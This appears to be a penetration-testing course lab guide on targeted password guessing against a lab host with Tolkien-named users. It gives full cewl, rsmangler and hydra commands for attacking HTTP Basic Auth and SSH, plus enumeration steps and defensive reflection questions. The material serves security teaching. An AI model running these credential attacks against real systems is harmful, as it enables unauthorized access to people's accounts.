## Overview
This lab focuses on informed password guessing attacks against a target system. You'll learn to create custom wordlists from website content, mangle them to create password variants, and use automated tools to guess passwords for both web authentication and SSH access.

---

## Quick Reference

**Target:** 10.0.5.21  
**Target Users:** Frodo, Pippin, Bilbo, Samwise  
**Attack Methods:** HTTP Basic Auth, SSH  
**Tools:** cewl, rsmangler, hydra/medusa/ncrack  
**Time Estimate:** 2-3 hours  

---

## Objectives

By the end of this lab, you will:
1. Use DNS lookups to identify target hostname
2. Enumerate services and hidden directories on target
3. Create custom wordlists using cewl
4. Mangle wordlists using rsmangler
5. Perform password guessing attacks against HTTP authentication
6. Perform password guessing attacks against SSH
7. Successfully compromise at least 3 out of 4 user accounts

---

## Important Context

### Password Guessing vs. Brute Force
- **Password Guessing:** Informed attacks using likely passwords (what this lab focuses on)
  - Uses targeted wordlists based on reconnaissance
  - Much faster and more efficient
  - Higher success rate with proper wordlist creation
  
- **Brute Force:** Trying all possible combinations
  - Extremely processor-intensive
  - Takes very long time
  - Often impractical for modern password lengths

### Why This Matters
- Many users choose passwords related to their interests, hobbies, or personal information
- Websites and social media provide valuable intelligence for creating targeted wordlists
- This is often the **first step** in the exploitation stage of penetration testing

---

## Lab Scenario

**Intelligence gathered:**
- IP address 10.0.5.21 hosts biographical information about staff members
- This biographical information can be used to create targeted password wordlists
- System likely has weak passwords based on personal information
- Goal: Gain access to hidden resources and user accounts

---

## Phase 1: Reconnaissance

### 1. DNS Lookup of Target

**What you're doing:** Identifying the hostname associated with IP 10.0.5.21 using DNS

**From Kali Linux:**

#### Used nslookup with Shire DNS Server
```bash
# Use nslookup with specific DNS server (shire DNS)
nslookup 10.0.5.21 <shire-dns-ip>

# Example:
nslookup 10.0.5.21 10.0.5.2

# Alternative: Reverse DNS lookup
dig -x 10.0.5.21 @<shire-dns-ip>

# Another method: host command
host 10.0.5.21 <shire-dns-ip>
```

**Expected output format:**
```
Server:     10.0.5.2
Address:    10.0.5.2#53

21.5.0.10.in-addr.arpa    name = <hostname>.shire.local
```

**Documented findings:**
- IP Address: 10.0.5.21
- Hostname: [record the hostname returned]
- DNS Server used: 10.0.5.2 (shire DNS)

---

### 2. Service Enumeration

**What you're doing:** Scanning for open TCP ports and identifying service versions

**Performed comprehensive port scan:**
```bash
# TCP SYN scan with service version detection
sudo nmap -sV -sC 10.0.5.21

# More comprehensive scan
sudo nmap -p- -sV -sC -T4 10.0.5.21

# Save results to file
sudo nmap -sV -sC 10.0.5.21 -oN scan-results.txt
```

**Expected services:**
- Port 22/tcp - SSH (OpenSSH version)
- Port 80/tcp - HTTP (Apache/nginx version)
- Possibly other services

**Documentation format:**

| Port | State | Service | Version |
|------|-------|---------|---------|
| 22   | open  | ssh     | OpenSSH X.X |
| 80   | open  | http    | Apache X.X.X |

---

### 3. Web Directory Enumeration

**What you're doing:** Finding hidden directories on the web server using dirb

**Read about dirb:**
```bash
# View dirb manual
man dirb

# View help
dirb
```

**Ran dirb against target:**
```bash
# Basic dirb scan WITHOUT recursion
dirb http://10.0.5.21 -r

# Use specific wordlist
dirb http://10.0.5.21 /usr/share/wordlists/dirb/common.txt -r

# Save results to file
dirb http://10.0.5.21 -r -o dirb-results.txt
```

**Key flags:**
- `-r`: Disable recursive scanning (required for this lab)
- `-o`: Output results to file

**Expected findings:**
- /bios - Public biographical pages
- Hidden/protected directories (look for HTTP 401 or 403 responses)

**Documented findings:**
```
+ http://10.0.5.21/bios (CODE:200|SIZE:XXXX)
+ http://10.0.5.21/[secret-directory] (CODE:401|SIZE:XXX)
```

---

### 4. Accessed Protected Directory

**What you're doing:** Attempting to access discovered protected directories

**From web browser or command line:**
```bash
# Using curl to test protected directory
curl http://10.0.5.21/[protected-directory]/

# Expected: HTTP 401 Unauthorized
```

**From web browser:**
- Navigated to: `http://10.0.5.21/[protected-directory]/`
- **IMPORTANT:** Include trailing slash `/`
- Browser displayed authentication prompt:
  - Username field
  - Password field
  - Realm/domain information

**Screenshot should capture:**
- URL in address bar (with trailing slash)
- HTTP Basic Authentication popup dialog
- Server name or authentication realm

---

## Phase 2: Wordlist Creation

### 5. Explored Target Website

**What you're doing:** Manually reviewing biographical pages to understand content

**From web browser:**
```
http://10.0.5.21/bios
```

**Reviewed each staff member's biography:**
- Frodo's full biography page
- Pippin's full biography page  
- Bilbo's full biography page
- Samwise's full biography page

**Noted:**
- Proper nouns (names, places)
- Hobbies and interests
- Significant dates or numbers
- Unique words or phrases
- Personal details

**Important:** Use FULL biography pages, not shortened summaries

---

### 6. Created Custom Wordlists with cewl

**What you're doing:** Crawling each biography page to extract potential password words

**Read cewl documentation:**
```bash
# View manual
man cewl

# View help
cewl --help
```

**Key cewl parameters:**
- `-d`: Depth to spider (how many links deep to follow)
- `-m`: Minimum word length
- `-w`: Write output to file
- `--with-numbers`: Include words with numbers

#### Created Wordlist for Frodo
```bash
# Crawl Frodo's biography page
cewl -d 0 -m 5 -w frodo.txt http://10.0.5.21/bios/frodo

# Alternative with more options
cewl -d 0 -m 5 --with-numbers -w frodo.txt http://10.0.5.21/bios/frodo

# View word count
wc -l frodo.txt
```

**Note on depth flag (`-d`):**
- `-d 0`: Only crawl the specified page (no following links)
- `-d 1`: Crawl specified page and pages one link away
- Adjust as needed to capture full biography without extra pages

#### Created Wordlist for Pippin
```bash
# Crawl Pippin's biography
cewl -d 0 -m 5 -w pippin.txt http://10.0.5.21/bios/pippin

# Verify output
wc -l pippin.txt
cat pippin.txt | head -20
```

#### Created Wordlist for Bilbo
```bash
# Crawl Bilbo's biography
cewl -d 0 -m 5 -w bilbo.txt http://10.0.5.21/bios/bilbo

# Verify output
wc -l bilbo.txt
```

#### Created Wordlist for Samwise
```bash
# Crawl Samwise's biography
cewl -d 0 -m 5 -w samwise.txt http://10.0.5.21/bios/samwise

# Verify output
wc -l samwise.txt
```

---

### 7. Trimmed and Refined Wordlists

**What you're doing:** Creating smaller, more focused wordlists for each user

**Identified high-value words:**
- **Proper nouns** (names, places, organizations)
- Hobby-related terms
- Significant words unique to that person
- Memorable phrases or terms

**Edited each wordlist:**
```bash
# Create small version of Frodo's list
nano frodo.small.txt
```

**In nano editor:**
- Selected 4-5 most unique/interesting words
- Focused on **proper nouns** from bio page
- Removed common words: the, and, is, from, with, about, etc.
- Kept words likely to be passwords
- **IMPORTANT:** Added blank line at end of file (press Enter after last word)

**Example selection criteria:**
```
Keep:
- Character names (Gandalf, Aragorn)
- Place names (Rivendell, Mordor)
- Significant items (Ring, Sting)
- Hobbies (gardening, pipe-weed)

Remove:
- Articles (the, a, an)
- Prepositions (of, in, at, from)
- Common verbs (is, was, said)
- Generic words (very, some, much)
```

**Repeated for all users:**
```bash
# Create small wordlists for each user
nano bilbo.small.txt    # 4-5 unique words + blank line at end
nano frodo.small.txt    # 4-5 unique words + blank line at end
nano pippin.small.txt   # 4-5 unique words + blank line at end
nano samwise.small.txt  # 4-5 unique words + blank line at end
```

**Verified word counts:**
```bash
wc -l *.small.txt

# Example output:
# 11 bilbo.small.txt
# 16 frodo.small.txt
# 20 pippin.small.txt
# 29 samwise.small.txt
# 76 total
```

---

## Phase 3: Wordlist Mangling

### 8. Understanding rsmangler

**What you're doing:** Creating password variants from base words

**Read rsmangler documentation:**
```bash
# View manual
man rsmangler

# View help
rsmangler --help
```

**rsmangler transformations:**
- Adds numbers (1-9, years)
- Leetspeak (a→4, e→3, i→1, o→0, s→5)
- Mixed case variations (Capitalize, UPPERCASE, lowercase)
- Special characters (!@#$%^&*)
- Common substitutions and combinations

**Key parameters:**
- `--min`: Minimum password length
- `--max`: Maximum password length
- `--file`: Input wordlist file
- `--output`: Output file for mangled words
- Various flags to disable certain mangles (check man page)

---

### 9. Mangled Wordlists for Each User

**What you're doing:** Creating password variant lists from your small wordlists

**Lab constraints:**
- Password length: 9-12 characters (use `--min 9 --max 12`)
- Target list size: Under 1,500 entries per user
- Use `wc -l` to verify list sizes

#### Mangled Frodo's Wordlist
```bash
# Mangle Frodo's small wordlist
rsmangler --file frodo.small.txt --min 9 --max 12 --output frodo.mangled.txt

# Check word count
wc -l frodo.mangled.txt

# Expected: Around 2,913 words (adjust if too many)
```

**If list too large:**
```bash
# Be more selective with small wordlist
# Or disable certain mangles (check man page for flags)
rsmangler --file frodo.small.txt --min 9 --max 12 --output frodo.mangled.txt --no-common
```

#### Mangled Bilbo's Wordlist
```bash
rsmangler --file bilbo.small.txt --min 9 --max 12 --output bilbo.mangled.txt

wc -l bilbo.mangled.txt
# Expected: Around 1,572 words
```

#### Mangled Pippin's Wordlist
```bash
rsmangler --file pippin.small.txt --min 9 --max 12 --output pippin.mangled.txt

wc -l pippin.mangled.txt
# Expected: Around 4,164 words (may need to trim source list)
```

#### Mangled Samwise's Wordlist
```bash
rsmangler --file samwise.small.txt --min 9 --max 12 --output samwise.mangled.txt

wc -l samwise.mangled.txt
# Expected: Around 4,348 words
```

---

### 10. Verified Final Wordlist Sizes

**Checked all mangled wordlists:**
```bash
# View all mangled wordlist sizes
wc -l *.mangled.txt

# Example output from lab:
# 1572 bilbo.mangled.txt
# 2913 frodo.mangled.txt
# 4164 pippin.mangled.txt
# 4348 samwise.mangled.txt
# 12997 total
```

**If any lists too large (>5000 entries):**
```bash
# Reduce source wordlist further
# Remove less unique words from .small.txt
# Re-run rsmangler
```

**Inspected sample outputs:**
```bash
# View first 20 entries of mangled list
head -20 frodo.mangled.txt

# View last 20 entries
tail -20 frodo.mangled.txt

# Search for specific patterns
grep -i "baggins" frodo.mangled.txt
```

---

## Phase 4: Password Guessing - HTTP Authentication

### 11. Researched Password Guessing Tools

**What you're doing:** Evaluating tools for automated password attacks

**Three main options:**

#### Hydra
```bash
# Check if installed
which hydra

# View help
hydra -h

# View modules
hydra -U http-get
```

**Pros:**
- Very popular and well-documented
- Fast and reliable
- Supports many protocols
- Good for this lab (tested and verified)

#### Medusa
```bash
# Check if installed
which medusa

# View help
medusa -h

# View modules
medusa -d
```

**Pros:**
- Parallel testing capabilities
- Modular design
- Good for multiple targets

#### Ncrack
```bash
# Check if installed
which ncrack

# View help
ncrack -h
```

**Pros:**
- Part of Nmap project
- Good performance
- Clean output

**Decision:** Chose **hydra** for this lab (recommended and verified)

---

### 12. Prepared for HTTP Password Guessing

**Important information:**
- **Usernames:** First names only (lowercase): samwise, pippin, bilbo, frodo
- **Target URL:** Protected directory found in dirb scan
- **⚠️ CRITICAL:** URL must end with trailing slash `/` or hydra gives false positives!

**Format for HTTP Basic Auth:**
- Protocol: http-get
- Target: 10.0.5.21
- Path: /[protected-directory]/ (with trailing slash!)
- Usernames: samwise, pippin, bilbo, frodo
- Passwords: mangled wordlists

---

### 13. Performed Password Guessing - Frodo

**What you're doing:** Using hydra to guess Frodo's HTTP password
```bash
# Hydra attack against HTTP Basic Auth
hydra -l frodo -P frodo.mangled.txt 10.0.5.21 http-get /[protected-directory]/

# With verbose output
hydra -l frodo -P frodo.mangled.txt 10.0.5.21 http-get /[protected-directory]/ -V

# Example with actual protected directory name:
hydra -l frodo -P frodo.mangled.txt 10.0.5.21 http-get /secret/ -V
```

**Hydra parameters explained:**
- `-l frodo`: Single username (frodo)
- `-P frodo.mangled.txt`: Password list file
- `10.0.5.21`: Target IP
- `http-get`: Attack module for HTTP GET Basic Auth
- `/secret/`: Protected directory path (with trailing slash!)
- `-V`: Verbose mode (shows each attempt)

**Expected output when password found:**
```
[80][http-get] host: 10.0.5.21   login: frodo   password: [PASSWORD]
1 of 1 target successfully completed, 1 valid password found
```

**Documented:**
- Username: frodo
- Password found: [record password]
- Time taken: [record approximate time]
- Number of attempts before success

---

### 14. Verified HTTP Access - Frodo

**⚠️ IMPORTANT:** Always verify successful credentials!

**From web browser:**
```
http://10.0.5.21/[protected-directory]/
```

**When authentication prompt appeared:**
- Username: `frodo`
- Password: [password found by hydra]
- Clicked OK/Login

**Successful access indicators:**
- No more authentication prompts
- Directory listing or page content displayed
- HTTP 200 status (not 401 Unauthorized)

**If access failed:**
- Double-check username (lowercase, no trailing spaces)
- Verify password exactly as reported by hydra
- Ensure URL has trailing slash
- Try different browser (clear cache)

---

### 15. Performed Password Guessing - Bilbo
```bash
# Hydra attack for Bilbo
hydra -l bilbo -P bilbo.mangled.txt 10.0.5.21 http-get /[protected-directory]/ -V

# Document results
# Username: bilbo
# Password: [record if found]
```

**Verified access in browser:**
- URL: `http://10.0.5.21/[protected-directory]/`
- Username: bilbo
- Password: [found password]
- Confirmed successful authentication

---

### 16. Performed Password Guessing - Samwise
```bash
# Hydra attack for Samwise
hydra -l samwise -P samwise.mangled.txt 10.0.5.21 http-get /[protected-directory]/ -V

# Document results
# Username: samwise
# Password: [record if found]
```

**Verified access in browser:**
- URL: `http://10.0.5.21/[protected-directory]/`
- Username: samwise
- Password: [found password]
- Confirmed successful authentication

---

### 17. Performed Password Guessing - Pippin (if needed)
```bash
# Hydra attack for Pippin
hydra -l pippin -P pippin.mangled.txt 10.0.5.21 http-get /[protected-directory]/ -V

# Document results
# Username: pippin
# Password: [record if found]
```

**Verified access in browser**

**Goal:** Successfully compromise **at least 3 out of 4** HTTP accounts

---

## Phase 5: Password Guessing - SSH Accounts

### 18. Prepared for SSH Password Guessing

**Important information:**
- **Usernames:** first.lastname format (e.g., frodo.baggins, bilbo.baggins, samwise.gamgee)
- **Note:** Pippin is a nickname, so his account is likely under real first name (if applicable)
- **Target:** 10.0.5.21:22 (SSH)
- **Challenge:** SSH often tears down sessions after 3 failed attempts (slows down attack)

**SSH username format conversion:**
- frodo → frodo.baggins
- bilbo → bilbo.baggins
- samwise → samwise.gamgee
- pippin → [use real first name if known, or skip]

---

### 19. Performed SSH Password Guessing - Frodo

**What you're doing:** Using hydra to guess SSH passwords
```bash
# Hydra attack against SSH
hydra -l frodo.baggins -P frodo.mangled.txt ssh://10.0.5.21

# With verbose output
hydra -l frodo.baggins -P frodo.mangled.txt ssh://10.0.5.21 -V

# Alternative syntax
hydra -l frodo.baggins -P frodo.mangled.txt 10.0.5.21 ssh

# With threading control (slower but more reliable)
hydra -l frodo.baggins -P frodo.mangled.txt ssh://10.0.5.21 -t 4
```

**Hydra parameters for SSH:**
- `-l frodo.baggins`: Username in first.lastname format
- `-P frodo.mangled.txt`: Password list
- `ssh://10.0.5.21`: Target with protocol
- `-t 4`: Use 4 parallel tasks (prevents connection overload)

**Expected output when password found:**
```
[22][ssh] host: 10.0.5.21   login: frodo.baggins   password: [PASSWORD]
1 of 1 target successfully completed, 1 valid password found
```

**Documented:**
- Username: frodo.baggins
- Password: [record password]
- Time taken: [typically slower than HTTP due to SSH delays]

---

### 20. Verified SSH Access - Frodo

**Tested SSH login:**
```bash
# SSH to target with found credentials
ssh frodo.baggins@10.0.5.21

# When prompted for password, enter found password
Password: [password found by hydra]
```

**Successful login indicators:**
```bash
# You should see shell prompt
frodo.baggins@hostname:~$

# Verify who you are
whoami
# Output: frodo.baggins

# Check current directory
pwd
# Output: /home/frodo.baggins

# Exit
exit
```

**If login failed:**
- Verify exact username (check for typos)
- Verify exact password (case-sensitive!)
- Try password in browser HTTP auth (confirm it's correct)
- Check if account exists: `ssh frodo.baggins@10.0.5.21` (will prompt for password if exists)

---

### 21. Performed SSH Password Guessing - Bilbo
```bash
# Hydra attack for Bilbo's SSH
hydra -l bilbo.baggins -P bilbo.mangled.txt ssh://10.0.5.21 -t 4 -V

# Document results
# Username: bilbo.baggins
# Password: [record if found]
```

**Verified SSH access:**
```bash
ssh bilbo.baggins@10.0.5.21
# Enter found password
whoami
exit
```

---

### 22. Performed SSH Password Guessing - Samwise
```bash
# Hydra attack for Samwise's SSH
hydra -l samwise.gamgee -P samwise.mangled.txt ssh://10.0.5.21 -t 4 -V

# Document results
# Username: samwise.gamgee
# Password: [record if found]
```

**Verified SSH access:**
```bash
ssh samwise.gamgee@10.0.5.21
# Enter found password
whoami
exit
```

---

### 23. Performed SSH Password Guessing - Pippin (Optional)

**Note:** Pippin may use different first name or may not have account
```bash
# Try if you know real first name
hydra -l [firstname].took -P pippin.mangled.txt ssh://10.0.5.21 -t 4 -V

# Or try pippin if account exists
hydra -l pippin.took -P pippin.mangled.txt ssh://10.0.5.21 -t 4 -V
```

**Goal:** Successfully compromise **at least 3 out of 4** SSH accounts

---

## Summary of Compromised Accounts

### HTTP Basic Auth Results
| Username | Password | Status | Verified |
|----------|----------|--------|----------|
| frodo | [password] | ✅ Success | ✅ Yes |
| bilbo | [password] | ✅ Success | ✅ Yes |
| samwise | [password] | ✅ Success | ✅ Yes |
| pippin | [password] | ⚠️ Optional | ⚠️ Optional |

### SSH Access Results
| Username | Password | Status | Verified |
|----------|----------|--------|----------|
| frodo.baggins | [password] | ✅ Success | ✅ Yes |
| bilbo.baggins | [password] | ✅ Success | ✅ Yes |
| samwise.gamgee | [password] | ✅ Success | ✅ Yes |
| [firstname].took | [password] | ⚠️ Optional | ⚠️ Optional |

---

## Deliverables Checklist

### Deliverable 1: DNS Lookup ✅
**Required screenshot showing:**
- Command used: `nslookup 10.0.5.21 <shire-dns-ip>`
- DNS server used
- Returned hostname for 10.0.5.21

---

### Deliverable 2: Service Enumeration ✅
**Required screenshot showing:**
- Command used: `nmap -sV -sC 10.0.5.21`
- Open ports discovered
- Service versions identified
- Full scan results

---

### Deliverable 3: Directory Enumeration ✅
**Required screenshot showing:**
- Command used: `dirb http://10.0.5.21 -r`
- Directories discovered
- Secret/protected directories found
- HTTP status codes for each

---

### Deliverable 4: Protected Directory Access ✅
**Required screenshot showing:**
- Browser accessing protected directory
- URL with trailing slash: `http://10.0.5.21/[protected-dir]/`
- HTTP Basic Authentication prompt
- Username and password fields visible

---

### Deliverable 5: HTTP Password Guessing (3+ accounts) ✅
**Required screenshot(s) showing:**

**For each of 3+ accounts:**
1. **Tool execution:**
   - Full hydra command used
   - Target details
   - Wordlist specified
   - Output showing password found

2. **Browser validation:**
   - URL being accessed
   - Successful login (no auth prompt)
   - Directory contents or page displayed
   - Username visible in browser (if shown)

**Example screenshot content:**
```
Terminal showing:
hydra -l frodo -P frodo.mangled.txt 10.0.5.21 http-get /secret/ -V
...
[80][http-get] host: 10.0.5.21   login: frodo   password: Baggins123!

Browser showing:
http://10.0.5.21/secret/
[Directory listing or page content - NOT authentication prompt]
```

---

### Deliverable 6: SSH Password Guessing (3+ accounts) ✅
**Required screenshot(s) showing:**

**For each of 3+ accounts:**
1. **Hydra output:**
   - Full command used
   - Target and username
   - Password found
   - Success message

2. **SSH verification:**
   - Successful SSH login
   - `whoami` command showing correct user
   - Shell prompt with username@hostname

**Example screenshot content:**
```
Terminal 1:
hydra -l frodo.baggins -P frodo.mangled.txt ssh://10.0.5.21 -t 4
...
[22][ssh] host: 10.0.5.21   login: frodo.baggins   password: Baggins123!

Terminal 2:
ssh frodo.baggins@10.0.5.21
Password: [entered]
frodo.baggins@target:~$ whoami
frodo.baggins
```

---

### Deliverable 7: Technical Journal ✅
**Required wiki page must include:**

#### CEWL Notes
- Purpose and usage of cewl
- Command syntax and important flags
- Depth flag (`-d`) explanation
- Example commands used in lab
- Tips for extracting good wordlists

**Example section:**
```markdown
## Using CEWL

CEWL (Custom Word List generator) crawls websites to create wordlists.

### Basic syntax:
cewl -d [depth] -m [min-length] -w [output-file] [URL]

### Key flags:
- `-d`: Depth to spider (0 = current page only)
- `-m`: Minimum word length (recommend 5+)
- `-w`: Output file
- `--with-numbers`: Include words containing numbers

### Lab usage:
cewl -d 0 -m 5 -w frodo.txt http://10.0.5.21/bios/frodo

### Tips:
- Use -d 0 for specific pages to avoid crawling entire site
- Focus on biographical or personal pages
- Look for proper nouns and unique terms
```

#### RSMangler Notes
- Purpose of wordlist mangling
- Command syntax and parameters
- Password length constraints
- Example commands with parameters used

**Example section:**
```markdown
## Using RSMangler

RSMangler creates password variants through:
- Leetspeak (a→4, e→3, etc.)
- Number additions
- Case variations
- Special characters

### Basic syntax:
rsmangler --file [input] --min [length] --max [length] --output [output]

### Lab usage:
rsmangler --file frodo.small.txt --min 9 --max 12 --output frodo.mangled.txt

### Parameters used:
- `--min 9`: Minimum 9 characters
- `--max 12`: Maximum 12 characters
- Target: <1500 words per list

### Important:
- Input file must have blank line at end
- Check output size with: wc -l file.txt
```

#### Issues and Resolutions
- Any problems encountered
- Error messages received
- How issues were resolved
- Workarounds implemented

**Example section:**
```markdown
## Issues Encountered

### Issue 1: RSMangler newline error
**Problem:** rsmangler failed with "no newline" error
**Solution:** Added blank line at end of input file using nano

### Issue 2: Hydra false positives
**Problem:** Hydra reported success but login failed
**Solution:** Added trailing slash to directory path in URL

### Issue 3: SSH connection refused
**Problem:** Hydra couldn't connect to SSH
**Solution:** Reduced parallel threads using -t 4 flag
```

#### Password Attack Tool Notes
- Comparison of hydra, medusa, ncrack
- Which tool(s) you used and why
- Syntax examples for each
- Performance observations

**Example section:**
```markdown
## Password Attack Tools

### Hydra
**Chosen for this lab** - well-tested and documented

HTTP Basic Auth:
hydra -l [user] -P [passlist] [target] http-get /[path]/

SSH:
hydra -l [user] -P [passlist] ssh://[target] -t 4

### Medusa
Alternative option - good parallel capabilities

Syntax:
medusa -h [target] -u [user] -P [passlist] -M http -m DIR:/[path]

### Ncrack
Part of nmap suite - clean output

Syntax:
ncrack -p ssh:22 -u [user] -P [passlist] [target]
```

#### Credentials Found
**IMPORTANT NOTE:**
```markdown
## Discovered Credentials

These credentials will be useful for future labs and targets.

| Service | Username | Password | Notes |
|---------|----------|----------|-------|
| HTTP | frodo | [redacted] | Protected directory |
| SSH | frodo.baggins | [redacted] | Same password |
| HTTP | bilbo | [redacted] | Protected directory |
| SSH | bilbo.baggins | [redacted] | Same password |
| HTTP | samwise | [redacted] | Protected directory |
| SSH | samwise.gamgee | [redacted] | Same password |

**Security Note:** All users were using passwords based on proper nouns 
from their biographical information. Demonstrates importance of avoiding 
personal information in passwords.
```

---

### Deliverable 8: Password Security Reflection

**Required: Answer the following questions**

#### Question 1: Are your own passwords guessable?
**Consider:**
- Do you use personal information (names, birthdates, hobbies)?
- Are they based on dictionary words?
- Could someone create a wordlist about you?
- Would they appear in biographical information about you?

**Self-assessment:**
- Review your common passwords
- Think about what's publicly known about you
- Consider social media, websites, professional bios

#### Question 2: Are they repeated over multiple systems?
**Consider:**
- Same password for multiple accounts?
- Slight variations of same base password?
- Pattern you follow across sites?

**Risks of password reuse:**
- One breach compromises all accounts
- Credential stuffing attacks
- Cross-site tracking

#### Question 3: Are they included in lists like rockyou?
**Test your passwords:**
```bash
# Check if password appears in rockyou wordlist
grep "yourpassword" /usr/share/wordlists/rockyou.txt

# Search case-insensitive
grep -i "yourpassword" /usr/share/wordlists/rockyou.txt
```

**Common password lists:**
- rockyou.txt (14+ million passwords)
- common-passwords.txt
- passwords.txt from SecLists

#### Question 4: How can you improve your password tradecraft?

**Recommendations:**
- Use password manager (LastPass, 1Password, Bitwarden)
- Generate random passwords (not based on personal info)
- Unique password per account
- Enable multi-factor authentication (MFA/2FA)
- Minimum 12-16 characters
- Mix of uppercase, lowercase, numbers, symbols
- Avoid common substitutions (@ for a, 3 for e)
- Don't use patterns (Password1, Password2)

#### Question 5: What are you doing right?

**Good practices:**
- Already using password manager?
- MFA enabled on critical accounts?
- Long passwords (15+ characters)?
- Regular password updates?
- Different passwords per account?
- Using passphrases instead of passwords?

**Example reflection format:**
```markdown
## Password Security Self-Assessment

### Current State
- I currently use [describe password strategy]
- My passwords are [length] characters on average
- I [do/don't] reuse passwords across sites
- [X] accounts have MFA enabled

### Areas for Improvement
1. [Specific weakness identified]
2. [Specific weakness identified]
3. [Specific weakness identified]

### Action Plan
- [ ] Install password manager
- [ ] Generate new passwords for top 10 accounts
- [ ] Enable MFA on all critical accounts (email, banking, work)
- [ ] Create unique passwords for each account
- [ ] Use minimum 16 character passphrases

### What I'm Doing Right
- Already using MFA on email and banking
- Passwords are 12+ characters
- Don't use personal information in passwords
```

---

## Key Learning Points

### Reconnaissance Intelligence
- Public information (websites, bios) provides valuable intelligence
- Personal details often used in passwords
- Social media and biographical pages are goldmines for attackers

### Wordlist Creation
- Custom wordlists more effective than generic lists
- Proper nouns and unique terms make good password bases
- Web crawling automates intelligence gathering

### Password Patterns
- Users prefer memorable passwords
- Common patterns: Name + Number + Special Character
- Leetspeak substitutions predictable
- Personal information commonly incorporated

### Attack Techniques
- Informed guessing >> brute force
- Multiple attack vectors (HTTP, SSH)
- Username enumeration important
- Tool selection matters for different protocols

### Defense Lessons
- Don't use personal information in passwords
- Avoid patterns and common substitutions
- Use truly random passwords
- Enable MFA wherever possible
- Password managers essential

---

## Troubleshooting Guide

### CEWL Issues

**Problem:** CEWL not extracting enough words
```bash
Solution:
# Increase depth
cewl -d 1 -m 5 -w output.txt http://target/page

# Lower minimum word length
cewl -d 0 -m 3 -w output.txt http://target/page

# Include words with numbers
cewl -d 0 -m 5 --with-numbers -w output.txt http://target/page
```

**Problem:** CEWL timing out or hanging
```bash
Solution:
# Add timeout flag
cewl -d 0 -m 5 --timeout 10 -w output.txt http://target/page

# Reduce depth
cewl -d 0 -m 5 -w output.txt http://target/page
```

---

### RSMangler Issues

**Problem:** "No newline at end of file" error
```bash
Solution:
# Edit file in nano
nano wordlist.txt

# Press End to go to end of file
# Press Enter to add blank line
# CTRL+O to save, CTRL+X to exit

# Verify blank line exists
cat wordlist.txt | od -c | tail
```

**Problem:** Output file too large
```bash
Solution:
# Reduce source wordlist
# Keep only 3-4 most unique words

# Or adjust min/max length
rsmangler --file input.txt --min 10 --max 12 --output output.txt

# Check size
wc -l output.txt
```

---

### Hydra Issues

**Problem:** Hydra reports success but credentials don't work
```bash
Solution:
# FOR HTTP: Add trailing slash to URL
hydra -l user -P pass.txt 10.0.5.21 http-get /directory/
#                                                      ^ IMPORTANT!

# Test in browser with trailing slash
http://10.0.5.21/directory/
```

**Problem:** Hydra connection errors for SSH
```bash
Solution:
# Reduce parallel tasks
hydra -l user -P pass.txt ssh://10.0.5.21 -t 4

# Wait between attempts
hydra -l user -P pass.txt ssh://10.0.5.21 -t 1 -w 3
```

**Problem:** Hydra running too slowly
```bash
Solution:
# Increase parallel tasks (for HTTP only)
hydra -l user -P pass.txt 10.0.5.21 http-get /dir/ -t 16

# For SSH, keep low to avoid lockouts
hydra -l user -P pass.txt ssh://10.0.5.21 -t 4
```

**Problem:** Can't determine correct hydra syntax
```bash
Solution:
# View module help
hydra -U http-get
hydra -U ssh

# General help
hydra -h

# Example from help
hydra -l admin -P pass.txt http-get://10.0.5.21/admin/
```

---

### General Issues

**Problem:** Can't find discovered password in results
```bash
Solution:
# Hydra output scrolled past
# Redirect output to file
hydra -l user -P pass.txt target service > results.txt

# Or use tee to see and save
hydra -l user -P pass.txt target service | tee results.txt

# Search output file
grep "password:" results.txt
```

**Problem:** Wordlist not generating good results
```bash
Solution:
# Review source biographical page
# Look for more unique proper nouns
# Check for:
  - Unusual hobbies
  - Specific place names
  - Character names from fiction
  - Unique terms or jargon

# Create more focused small wordlist
# Re-run rsmangler
```

---

## Time-Saving Tips

### Efficient Wordlist Creation
```bash
# Create all cewl wordlists at once
for user in frodo bilbo samwise pippin; do
    cewl -d 0 -m 5 -w ${user}.txt http://10.0.5.21/bios/${user}
done

# Quick manual review and trimming required after
```

### Batch Mangling
```bash
# Mangle all wordlists with same parameters
for user in frodo bilbo samwise pippin; do
    rsmangler --file ${user}.small.txt --min 9 --max 12 --output ${user}.mangled.txt
done

# Check all sizes
wc -l *.mangled.txt
```

### Testing Multiple Users
```bash
# Create username file
cat > users-http.txt << EOF
frodo
bilbo
samwise
pippin
EOF

# Run hydra with username list
hydra -L users-http.txt -P combined.mangled.txt 10.0.5.21 http-get /secret/

# For SSH
cat > users-ssh.txt << EOF
frodo.baggins
bilbo.baggins
samwise.gamgee
EOF

hydra -L users-ssh.txt -P combined.mangled.txt ssh://10.0.5.21 -t 4
```

---

## Command Reference

### DNS Reconnaissance
```bash
# Reverse lookup with specific DNS
nslookup 10.0.5.21 <dns-server-ip>
dig -x 10.0.5.21 @<dns-server-ip>
host 10.0.5.21 <dns-server-ip>
```

### Port Scanning
```bash
# Service version scan
nmap -sV -sC 10.0.5.21

# Full port scan
nmap -p- -sV 10.0.5.21

# Save results
nmap -sV -sC 10.0.5.21 -oN scan.txt
```

### Web Enumeration
```bash
# Dirb without recursion
dirb http://10.0.5.21 -r

# With wordlist
dirb http://10.0.5.21 /usr/share/wordlists/dirb/common.txt -r

# Gobuster alternative
gobuster dir -u http://10.0.5.21 -w /usr/share/wordlists/dirb/common.txt --no-recursion
```

### Wordlist Creation
```bash
# CEWL
cewl -d 0 -m 5 -w output.txt http://target/page

# RSMangler
rsmangler --file input.txt --min 9 --max 12 --output output.txt

# Check size
wc -l file.txt

# View contents
head -20 file.txt
tail -20 file.txt
```

### Password Attacks
```bash
# Hydra HTTP Basic Auth
hydra -l username -P passwords.txt target http-get /path/

# Hydra SSH
hydra -l username -P passwords.txt ssh://target -t 4

# With username list
hydra -L users.txt -P passwords.txt target service

# Save output
hydra -l user -P pass.txt target service > results.txt
```

### Verification
```bash
# Test HTTP access
curl -u username:password http://10.0.5.21/protected/

# Test SSH access
ssh username@10.0.5.21

# Check who you are
whoami
id
```

---

## Additional Resources

### Wordlists
```bash
# Common locations
/usr/share/wordlists/
/usr/share/seclists/
/usr/share/wordlists/rockyou.txt.gz

# Uncompress rockyou
gunzip /usr/share/wordlists/rockyou.txt.gz

# SecLists (if not installed)
sudo apt install seclists
```

### Tools Documentation
```bash
# Manual pages
man cewl
man hydra
man nmap
man dirb

# Help flags
cewl --help
hydra -h
rsmangler --help
medusa -h
ncrack -h
```

